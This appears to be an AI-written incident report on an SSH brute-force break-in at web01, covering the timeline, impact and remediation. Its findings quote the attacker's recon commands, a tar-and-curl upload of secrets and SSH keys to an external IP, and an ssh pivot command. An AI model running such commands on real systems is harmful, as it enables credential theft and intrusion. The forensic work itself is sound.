All claims accepted. Here is the full incident report.

---

# Incident Report — web01 (Ubuntu 22.04)

## Executive Summary

On **April 13, 2026 at 02:11 UTC**, an external attacker at **198.51.100.147** launched an automated SSH brute-force attack against the `deploy` service account on web01. After 46 failed password guesses over ~2 minutes, they gained access at **02:13:22**. During a **24-minute session**, the attacker performed reconnaissance, **exfiltrated sensitive data** (application secrets, configuration files, and SSH private keys), and **attempted lateral movement** to an internal host (10.20.0.31). No persistent backdoor was installed on web01 in the available evidence.

---

## Findings

### 1. Initial Access — SSH Brute Force (CONFIRMED)

- **Attacker IP:** `198.51.100.147` (external)
- **Target account:** `deploy` (uid 1002)
- **46 failed password attempts** from 02:11:00 to 02:13:15 (auth.log lines 225–270)
- Attempts arrived at precise **3-second intervals** on different source ports — this is automated tooling, not a human
- **Successful password login** at 02:13:22 (auth.log line 271), just 7 seconds after the last failure
- This was the **only password-based login** in the entire log period (Apr 10–14). All legitimate deploy logins used public-key authentication from internal IPs (10.20.0.14, 10.20.0.22, 10.20.0.37)
- **Confidence: CONFIRMED** — independently verified against raw auth.log

### 2. Post-Compromise Reconnaissance (INFERENCE — high confidence)

Once logged in, the attacker ran a standard enumeration playbook (deploy `.bash_history` lines 14–18, 22):

| Command | Purpose |
|---------|---------|
| `id` | Check current user/group privileges |
| `uname -a` | Identify OS and kernel |
| `cat /etc/passwd` | Enumerate local user accounts |
| `ls -la /var/www/shop` | Discover the web application |
| `cat /var/www/shop/.env` | Read application secrets (DB creds, API keys) |
| `cat ~/.ssh/known_hosts` | Identify lateral-movement targets |

**Confidence: INFERENCE** — commands are in deploy's bash_history with no timestamps, so exact timing within the session is unavailable. The sequence is consistent with the attacker's session window (02:13–02:37) and these commands were not present in deploy's earlier legitimate history (lines 1–13 show normal deployment work).

### 3. Data Exfiltration (INFERENCE — high confidence)

The attacker staged and exfiltrated three categories of sensitive data (`.bash_history` lines 19–21):

```
tar czf /tmp/.c.tgz /var/www/shop/.env /var/www/shop/config /home/deploy/.ssh
curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u
rm -f /tmp/.c.tgz
```

**What was stolen:**
- **`/var/www/shop/.env`** — Laravel environment file, likely containing database credentials, API keys, app secrets, mail config
- **`/var/www/shop/config/`** — Application configuration directory
- **`/home/deploy/.ssh/`** — SSH private keys (id_ed25519), known_hosts, potentially authorized_keys

**Exfil method:** HTTP upload (`curl -T`) to the attacker's own IP on port 8000, with a hidden archive name (`.c.tgz`) and silent mode (`-s`). The archive was deleted immediately after upload.

**Confidence: INFERENCE** — the commands are in bash_history but we cannot independently confirm the curl succeeded (no network capture). However, the sequence (create → upload → delete) is unambiguous in intent, and the stolen SSH keys represent a severe credential compromise.

### 4. Lateral Movement Attempt (INFERENCE — medium confidence)

```
ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'
```

The attacker attempted to pivot to internal host **10.20.0.31** using the deploy account's SSH private key, with host-key verification disabled. The remote command (`hostname; id`) is classic post-pivot reconnaissance.

**Confidence: INFERENCE** — the command is in bash_history, but whether it succeeded cannot be determined from web01's logs alone. **10.20.0.31 must be investigated separately.**

### 5. No Persistence Detected (INFERENCE — moderate confidence)

Scans for persistence mechanisms found **nothing**:
- No malicious cron jobs, systemd units, or timers
- No unauthorized SSH keys in authorized_keys files
- No new user accounts created (auth_user_events: empty)
- No webshells in web roots
- No suspicious shell init files, ld.so.preload, or rc.local
- No AI/agent tooling signatures

**Confidence: INFERENCE** — the filesystem image is partial (no `/root` home, no `/etc/cron.d`, no `/etc/systemd`). Persistence in unimaged areas cannot be ruled out. The attacker's approach (smash-and-grab + lateral movement) is consistent with not needing persistence — they already have the SSH keys to return.

### 6. Background Scanning Noise (INFERENCE)

15 other external IPs each made exactly 1 failed SSH login against generic usernames (oracle, admin, test, user, ubuntu). This is normal internet background noise and unrelated to the targeted attack.

---

## Attack Timeline

| Time (Apr 13) | Event | Source |
|---|---|---|
| 02:11:00 | Brute force begins — first failed password for deploy | auth.log:225 |
| 02:13:15 | Last failed attempt (#46) | auth.log:270 |
| 02:13:22 | **Successful password login** as deploy | auth.log:271 |
| 02:13–02:37 | Recon → exfil → lateral movement attempt | .bash_history:14–23 |
| 02:37:42 | Attacker session closes | auth.log:275 |

---

## Impact Assessment

| Asset | Status | Severity |
|---|---|---|
| `deploy` account password | **Compromised** | Critical |
| `/var/www/shop/.env` (DB creds, API keys) | **Exfiltrated** | Critical |
| `/home/deploy/.ssh/id_ed25519` (SSH private key) | **Exfiltrated** | Critical |
| `/var/www/shop/config/` (app config) | **Exfiltrated** | High |
| Internal host 10.20.0.31 | **Possibly compromised** (needs investigation) | High |
| web01 persistence | None found (partial evidence) | Medium |

---

## Recommended Immediate Actions

1. **Rotate all credentials** in `/var/www/shop/.env` — database passwords, API keys, app key, mail credentials
2. **Revoke and regenerate** deploy's SSH keypair on all hosts that trust it
3. **Reset deploy's password** and enforce key-only SSH auth (disable `PasswordAuthentication`)
4. **Investigate 10.20.0.31** for signs of compromise via the stolen deploy key
5. **Block 198.51.100.147** at the perimeter firewall
6. **Collect full disk image** of web01 (the partial image available here does not include /root, cron, or systemd directories)
7. **Deploy fail2ban** or equivalent rate-limiting on SSH
8. **Audit all hosts** where deploy's ED25519 key fingerprints (`Pq7rW2nL8sYd`, `k1Qx9mZ3vT0b`, `Zt4hJ6cB1uKe`) were authorized